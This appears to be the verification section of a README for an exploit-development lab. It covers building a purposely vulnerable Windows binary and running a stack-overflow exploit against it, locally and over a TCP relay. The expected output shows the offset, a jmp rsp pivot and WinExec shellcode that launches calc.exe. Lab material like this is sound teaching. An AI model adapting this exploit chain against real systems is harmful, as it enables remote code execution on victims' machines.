# 4. Verification

## Linux

```sh
make clean
make test
make test-remote
```

`make test` statically validates both PE files and the ELF twin, then runs the native exploit. `make test-remote` exercises the same payload through `server.cpp`.

A PE file cannot be executed on the Linux build host. The PEs are statically checked here.

## Windows

Use a disposable Windows VM with no real credentials or internal network access.

On the build host:

```sh
make clean
make all
```

Copy these files into the VM:

```text
vuln_x86.exe
vuln_x64.exe
exploit_x64.exe
server_x64.exe
```

Run locally inside the VM:

```cmd
exploit_x64.exe vuln_x64.exe
exploit_x64.exe vuln_x86.exe
```

Expected result: `calc.exe` opens and the tool reports exit code `42`.

For the TCP path:

```cmd
server_x64.exe vuln_x64.exe 4444 0.0.0.0
```

Then on the build host:

```sh
./build/exploit build/vuln_x64.exe --host <VM_IP> --port 4444
```

The local copy of `vuln_x64.exe` is required because the exploit parses symbols and IAT addresses from it.

## Expected derivation

```text
[*] imagebase: 0x41410000  ASLR=off  DEP=off
[*] offset   : 64 frame + 8 saved BP = 72
[*] pivot    : 0x41411490 (jmp rsp)
[*] strategy : WinExec shellcode -> ExitProcess(42)
[*] payload  : 146 bytes
```

The exact pivot address depends on compiler output and is read from the binary.

## Troubleshooting

- **Exit code is not `42`**: confirm the exploit and target came from the same `make all` run.
- **ASLR or DEP shows `on`**: rebuild with `make clean && make all`.
- **No Calculator window**: use `SW_SHOW`; the shellcode uses value `5`.
- **Connection refused**: the relay is one-shot and binds to loopback unless given `0.0.0.0`.
- **Base collision**: `0x41410000` is unusual but not guaranteed. Change `IMAGE_BASE` in the Makefile and rebuild; every address is derived from the binary.
